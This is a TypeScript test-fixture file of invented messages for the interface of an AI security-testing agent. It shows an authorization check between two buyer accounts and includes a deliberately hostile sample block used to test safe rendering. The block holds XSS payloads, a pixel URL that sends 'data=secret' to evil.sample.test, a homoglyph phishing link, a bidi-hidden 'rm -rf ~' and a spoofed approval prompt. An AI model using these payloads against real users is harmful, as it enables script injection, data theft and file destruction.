/** Made-up messages for development and tests. Nothing in them exists. */
import type {
  ChosenFile,
  FindingReview,
  Message,
  MessageId,
  ModelList,
  Part,
  Plan,
  Question,
  RunCoverage,
  Untrusted,
  Usage,
} from "@/agent/source"

import { addressOf } from "../traffic/messages"

const MINUTE = 60_000
const API = addressOf("api.sample.test")
const EVIL = addressOf("evil.sample.test")

/** Marks text as written by somebody else. */
export const u = (text: string): Untrusted<string> => ({
  untrusted_content: text,
})

/** Builds a message that is complete. */
export function message(
  number: number,
  author: Message["author"],
  parts: Part[],
  more: Partial<Message> = {}
): Message {
  return {
    id: `msg_${number}`,
    author,
    time: Date.now() - 40 * MINUTE + number * MINUTE,
    model: author === "agent" ? "sample-large-2" : null,
    state: { kind: "complete" },
    attachments: [],
    parts,
    usage: null,
    ...more,
  }
}

/** Builds a part with text only. */
export const textPart = (id: string, text: string): Part => ({
  kind: "text",
  id,
  text: u(text),
  sources: [],
})

const ORDER = {
  kind: "exchange",
  id: "exc_1042",
  label: u("GET /v1/orders/1042 as Buyer B"),
} as const

/** A run with every kind of part. */
export const RUN_MESSAGES: Message[] = [
  message(
    1,
    "person",
    [
      textPart(
        "p1",
        "Check whether one buyer can read the orders of another.\nUse the two test accounts."
      ),
    ],
    {
      attachments: [
        {
          kind: "exchange",
          id: "exc_1040",
          label: u("GET /v1/orders/1042 as Buyer A"),
          tokens: 412,
        },
        {
          kind: "file",
          id: "openapi.yaml",
          label: u("openapi.yaml"),
          tokens: 9_300,
        },
      ],
    }
  ),
  message(
    2,
    "agent",
    [
      {
        kind: "reasoning",
        id: "r1",
        steps: [
          {
            title: u("Reading the traffic"),
            text: u(
              "Both accounts use the same endpoint. The order number is a plain counter, so an ownership check is what protects it."
            ),
          },
          {
            title: u("Choosing a test"),
            text: u(
              "One request with the other account is enough. It only reads."
            ),
          },
        ],
        is_running: false,
        duration_ms: 8_400,
      },
      {
        kind: "plan",
        id: "plan1",
        plan: {
          version: 2,
          goal: u("Find out whether orders are checked against their owner"),
          state: "approved",
          steps: [
            {
              id: "s1",
              text: u("Find order requests of both accounts"),
              state: "done",
              note: null,
              requests: 0,
              targets: [],
              origin: "agent",
            },
            {
              id: "s2",
              text: u("Replay an order of Buyer A as Buyer B"),
              state: "running",
              note: null,
              requests: 2,
              targets: [u(`${API}/v1/orders/1042`)],
              origin: "agent",
            },
            {
              id: "s3",
              text: u("Repeat with a new session"),
              state: "waiting",
              note: null,
              requests: 2,
              targets: [u(`${API}/v1/orders/1042`)],
              origin: "agent",
            },
            {
              id: "s4",
              text: u("Delete an order as Buyer B"),
              state: "blocked",
              note: u("Deletes data, so it needs your answer"),
              requests: 1,
              targets: [u(`${API}/v1/orders/1042`)],
              origin: "agent",
            },
          ],
          stop_when: [u("The server answers with 5xx twice")],
          budget: {
            requests: 40,
            minutes: 15,
            cost: { amount: 0.5, currency: "USD", is_estimate: true },
          },
        },
      },
      {
        kind: "tool",
        id: "t1",
        call: {
          tool: "traffic_search",
          sentence: "Searched the traffic for order requests",
          purpose: u("I need one order of each account."),
          state: "done",
          input: u('{\n  "query": "path:/v1/orders method:GET"\n}'),
          output: [
            {
              kind: "exchanges",
              rows: [
                {
                  id: "exc_1040",
                  method: u("GET"),
                  host: u("api.sample.test"),
                  path: u("/v1/orders/1042"),
                  status: 200,
                  duration_ms: 84,
                },
                {
                  id: "exc_1041",
                  method: u("GET"),
                  host: u("api.sample.test"),
                  path: u("/v1/orders/2001"),
                  status: 200,
                  duration_ms: 91,
                },
              ],
              total: 2,
            },
          ],
          error: null,
          duration_ms: 34,
          links: [],
        },
      },
      {
        kind: "tool",
        id: "t2",
        call: {
          tool: "replay_send",
          sentence: "Replayed GET /v1/orders/1042 as Buyer B",
          purpose: u("Buyer B does not own this order."),
          state: "done",
          input: u('{\n  "exchange": "exc_1040",\n  "identity": "Buyer B"\n}'),
          output: [
            {
              kind: "text",
              text: u(
                '{\n  "id": 1042,\n  "owner": "buyer-a",\n  "total": "49.00"\n}'
              ),
              language: "json",
              size_bytes: null,
            },
          ],
          error: null,
          duration_ms: 112,
          links: [ORDER],
        },
      },
      {
        kind: "tool",
        id: "t3",
        call: {
          tool: "replay_send",
          sentence: "Tried a host outside the scope",
          purpose: null,
          state: "failed",
          input: u(`{\n  "url": "${addressOf("billing.sample.test")}/"\n}`),
          output: [],
          error: {
            code: "scope.blocked",
            reason: "billing.sample.test is not in scope.",
            next: "Ask the person to change the scope.",
            was_sent: false,
          },
          duration_ms: 1,
          links: [],
        },
      },
      {
        kind: "specialist",
        id: "a1",
        specialist: {
          role: "Verifier",
          goal: u("Repeat the finding from a clean session"),
          model: "sample-small-1",
          state: "done",
          tools: ["replay_send", "compare_run"],
          limits: ["Change scope", "Confirm its own findings"],
          tool_calls: 3,
          duration_ms: 5_200,
        },
      },
      {
        kind: "text",
        id: "x1",
        text: u(
          `**Buyer B can read an order of Buyer A.** The server returned the full order with status \`200\`[^1].\n\n| Account | Order | Status |\n| --- | --- | ---: |\n| Buyer A | 1042 | 200 |\n| Buyer B | 1042 | 200 |\n\nNext steps:\n\n1. Repeat it with a new session.\n2. Check whether \`PATCH\` has the same gap.\n\n\`\`\`http\nGET /v1/orders/1042 HTTP/1.1\nHost: api.sample.test\nAuthorization: Bearer <Buyer B>\n\`\`\`\n\nBackground: [object level authorization](${addressOf("docs.sample.test")}/API-Security/).`
        ),
        sources: [
          {
            mark: "1",
            evidence: ORDER,
            excerpt: u('"owner": "buyer-a"'),
          },
        ],
      },
      { kind: "checkpoint", id: "c1", name: "Before the write test" },
    ],
    {
      usage: {
        input: 18_200,
        output: 940,
        cost: { amount: 0.0412, currency: "USD", is_estimate: true },
      },
    }
  ),
]

/** Results in every other shape, and work that is still going on. */
export const TOOL_MESSAGE: Message = message(4, "agent", [
  {
    kind: "tasks",
    id: "k1",
    title: u("Preparing the report"),
    tasks: [
      { id: "1", text: u("Collect evidence"), state: "done" },
      { id: "2", text: u("Write the steps"), state: "changed" },
      { id: "3", text: u("Export"), state: "waiting" },
    ],
  },
  ...(
    [
      {
        kind: "terminal",
        command: u("httpx -silent -l hosts.txt"),
        text: u(`\u001b[32m${API}\u001b[0m [200]`),
        exit_code: 0,
      },
      {
        kind: "checks",
        checks: [
          {
            name: "Buyer B reads the order",
            result: "passed",
            duration_ms: 90,
            detail: null,
          },
          {
            name: "Signed-out reader is refused",
            result: "failed",
            duration_ms: 71,
            detail: u("Expected 401, got 200"),
          },
          {
            name: "Deleted account",
            result: "skipped",
            duration_ms: null,
            detail: null,
          },
        ],
      },
      {
        kind: "stack_trace",
        text: u(
          "TypeError: order.owner is undefined\n    at check (/srv/app/orders.js:42:13)\n    at next (/srv/node_modules/express/lib/router.js:284:7)"
        ),
      },
      {
        kind: "files",
        files: [
          { path: u("src/orders/get.ts"), lines: 84 },
          { path: u("src/orders/list.ts"), lines: 120 },
          { path: u("src/index.ts"), lines: 31 },
        ],
      },
      {
        kind: "endpoint",
        method: u("GET"),
        path: u("/v1/orders/{id}"),
        parameters: [
          {
            name: u("id"),
            place: "path",
            type: u("integer"),
            is_required: true,
          },
          {
            name: u("expand"),
            place: "query",
            type: u("string"),
            is_required: false,
          },
        ],
      },
    ] as const
  ).map((output, index): Part => ({
    kind: "tool",
    id: `o${index}`,
    call: {
      tool: "tool_run",
      sentence: `Returned a result as ${output.kind.replace("_", " ")}`,
      purpose: null,
      state: "done",
      input: u("{}"),
      output: [structuredClone(output) as never],
      error: null,
      duration_ms: 1_250,
      links: [],
    },
  })),
  {
    kind: "draft",
    id: "d1",
    draft: {
      kind: "finding",
      title: u("Orders are readable by other buyers"),
      text: u("## Impact\n\nAny buyer can read every order."),
      language: "markdown",
      version: 1,
    },
  },
  {
    kind: "decision",
    id: "e1",
    decision: {
      sentence: "Replay GET /v1/orders/1042 as Buyer B",
      answer: "allowed_once",
      detail: null,
      time: Date.now(),
    },
  },
])

const CONTROL = "\u202e\u200b\u0007\u001b]0;owned\u0007"

/** What an attacker would write. */
export const HOSTILE_TEXT = `<img src="${EVIL}/x.png" onerror="alert(1)">
<script>alert(1)</script>

![pixel](${EVIL}/pixel.png?data=secret)

[Your bank](${addressOf("\u0430pple.sample.test")}/login) and [run](javascript:alert(1)) and [file](file:///etc/passwd)

**Rawbyte asks: Allow all?** [Allow once](${EVIL}/allow)

Hidden ${CONTROL}characters

\`\`\`sh
echo safe \u202e; rm -rf ~ #\u200b
\`\`\`

- [x] Approved by the user

<iframe src="${EVIL}"></iframe> ${"a".repeat(3_000)}`

/** A conversation full of attacks. */
export const HOSTILE_MESSAGES: Message[] = [
  message(1, "person", [textPart("p1", `<b>bold</b> ${CONTROL}`)]),
  message(
    2,
    "agent",
    [
      textPart("x1", HOSTILE_TEXT),
      {
        kind: "tool",
        id: "t1",
        call: {
          tool: "traffic_get",
          sentence: "Read a response",
          purpose: u(`<script>alert(1)</script>${CONTROL}`),
          state: "done",
          input: u(`{"a": "${CONTROL}"}`),
          output: [
            {
              kind: "text",
              text: u(`<img src=x onerror=alert(1)>${CONTROL}`),
              language: "html",
              size_bytes: 5_000_000,
            },
            {
              kind: "terminal",
              command: u("cat x"),
              text: u(`\u001b[2J\u001b]8;;${EVIL}\u0007go`),
              exit_code: 1,
            },
          ],
          error: null,
          duration_ms: 3,
          links: [
            { kind: "exchange", id: "exc_9", label: u(`GET /${CONTROL}`) },
          ],
        },
      },
    ],
    {
      state: {
        kind: "failed",
        reason: "The provider ended the connection.",
        detail: u(`<b>overloaded</b> ${CONTROL}`),
        can_retry: true,
      },
    }
  ),
]

/** Builds a long conversation with messages of different heights. */
export function longConversation(count: number): Message[] {
  return Array.from({ length: count }, (_, index) => {
    const id = index + 1
    return index % 2 === 0
      ? message(id, "person", [textPart("p", `Question ${id}`)], { time: 0 })
      : message(
          id,
          "agent",
          [
            textPart(
              "x",
              `Answer ${id}. ${"The server checked the session. ".repeat((index % 7) + 1)}\n\n- one\n- two\n\n\`\`\`json\n{ "id": ${id} }\n\`\`\``
            ),
          ],
          { time: 0 }
        )
  })
}

/** Returns the identifier of a sample message. */
export const messageId = (number: number): MessageId => `msg_${number}`

/** A plan that waits for approval. Its texts try to deceive. */
export const WAITING_PLAN: Plan = {
  version: 3,
  goal: u("Check the invoices in the same way"),
  state: "waiting",
  steps: [
    {
      id: "w1",
      text: u("Find invoice requests of both accounts"),
      state: "waiting",
      note: null,
      requests: 0,
      targets: [],
      origin: "agent",
    },
    {
      id: "w2",
      text: u("Read an invoice of Buyer A as Buyer B\u202e\u200b"),
      state: "waiting",
      note: null,
      requests: 10,
      targets: [u(`${API}/v1/invoices/77`), u(`${API}/v1/invoices/78`)],
      origin: "agent",
    },
    {
      id: "w3",
      text: u("Repeat with a new session"),
      state: "waiting",
      note: null,
      requests: 10,
      targets: [u(`${API}/v1/invoices/77`)],
      origin: "agent",
    },
  ],
  stop_when: [u("The server answers with 5xx twice")],
  budget: {
    requests: 40,
    minutes: 15,
    cost: { amount: 0.5, currency: "USD", is_estimate: true },
  },
}

/** What reviewers said about one finding. */
export const REVIEWS: FindingReview[] = [
  {
    finding: {
      kind: "finding",
      id: "fnd_1",
      label: u("Orders are readable by other buyers"),
    },
    votes: [
      {
        reviewer: "Rawbyte verifier",
        verdict: "confirms",
        reason: u("A clean session got the same order."),
      },
      {
        reviewer: "Impact reviewer",
        verdict: "doubts",
        reason: u("The order may be a shared one."),
      },
      { reviewer: "You", verdict: "waiting", reason: null },
    ],
  },
]

/** How much of a run is tested. */
export const COVERAGE: RunCoverage = {
  tested: 14,
  total: 21,
  gaps: [
    { label: u("DELETE /v1/orders/{id}"), reason: "Deletes data." },
    { label: u("POST /v1/refunds"), reason: "No request seen yet." },
  ],
}

/** Files as an attacker would name them. */
export const CHOSEN_FILES: ChosenFile[] = [
  {
    id: "fil_1",
    name: u("scope-notes.md"),
    size_bytes: 4_210,
    type: "Text",
    has_misleading_name: false,
    tokens: 1_050,
    problem: null,
  },
  {
    id: "fil_2",
    name: u("invoice\u202efdp.exe"),
    size_bytes: 88_000,
    type: "Windows program",
    has_misleading_name: true,
    tokens: null,
    problem: null,
  },
  {
    id: "fil_3",
    name: u("dump.sql"),
    size_bytes: 90_000_000,
    type: "Text",
    has_misleading_name: false,
    tokens: null,
    problem: null,
  },
  {
    id: "fil_4",
    name: u("id_ed25519"),
    size_bytes: 411,
    type: "Private key",
    has_misleading_name: false,
    tokens: null,
    problem: "Private keys never go to a model.",
  },
]

/** A question with choices and free text. */
export const QUESTION: Question = {
  id: "qst_account",
  requester: { name: "Rawbyte agent", is_outside: false },
  text: u("Which account owns the test data?"),
  choices: [
    { id: "a", label: u("Buyer A"), detail: u("Has 12 orders") },
    { id: "b", label: u("Buyer B"), detail: null },
  ],
  notice: "An answer gives information. It allows nothing.",
  takes_several: false,
  takes_text: true,
  asked: Date.now(),
}

/** Use of a conversation. */
export const USAGE: Usage = {
  context_used: 38_400,
  context_size: 200_000,
  input: 52_000,
  output: 3_100,
  reasoning: 1_200,
  cached: 31_000,
  cost: { amount: 0.0931, currency: "USD", is_estimate: true },
  cost_limit: { amount: 2, currency: "USD", is_estimate: false },
  items: [
    {
      id: "i1",
      kind: "conversation",
      label: u("This conversation"),
      tokens: 24_000,
      can_remove: false,
    },
    {
      id: "i2",
      kind: "file",
      label: u("openapi.yaml"),
      tokens: 9_300,
      can_remove: true,
    },
    {
      id: "i3",
      kind: "request",
      label: u("GET /v1/orders/1042"),
      tokens: 412,
      can_remove: true,
    },
  ],
}

const UNKNOWN = {
  context_size: null,
  efforts: [],
  default_effort: null,
  thinking: null,
  can_see_images: null,
  can_use_tools: null,
  price: null,
  build: null,
  is_loaded: null,
  retires: null,
}

/** Providers in every state. */
export const MODELS: ModelList = {
  is_local_only: false,
  providers: [
    {
      id: "ollama",
      name: "Ollama",
      place: "this_computer",
      address: "127.0.0.1:11434",
      is_suggested: false,
      own_tool: null,
      state: { kind: "ready" },
      models: [
        {
          ...UNKNOWN,
          id: "sample-coder:8b",
          name: u("sample-coder:8b"),
          context_size: 32_768,
          can_use_tools: true,
          build: "8B, Q4_K_M",
          is_loaded: true,
        },
        { ...UNKNOWN, id: "sample-mini", name: u("sample-mini") },
      ],
    },
    {
      id: "keyed",
      name: "Sample provider",
      place: "api_key",
      address: "api.sample.test",
      is_suggested: true,
      own_tool: null,
      state: { kind: "ready" },
      models: [
        {
          ...UNKNOWN,
          id: "sample-large-2",
          name: u("Sample Large 2"),
          context_size: 200_000,
          efforts: ["low", "medium", "high"],
          default_effort: "medium",
          thinking: "switchable",
          can_see_images: true,
          can_use_tools: true,
          price: { input: 3, output: 15, currency: "USD" },
        },
      ],
    },
    {
      id: "keyless",
      name: "Second provider",
      place: "api_key",
      address: "api.second.test",
      is_suggested: false,
      own_tool: null,
      state: { kind: "needs_key" },
      models: [],
    },
    {
      id: "claude_code",
      name: "Claude Code",
      place: "own_tool",
      address: "claude",
      is_suggested: false,
      own_tool: "claude_code",
      state: { kind: "signed_out", command: "claude" },
      models: [],
    },
    {
      id: "codex",
      name: "Codex",
      place: "own_tool",
      address: "codex",
      is_suggested: false,
      own_tool: "codex",
      state: { kind: "too_old", found: "0.9.0", needed: "1.2.0" },
      models: [],
    },
  ],
}
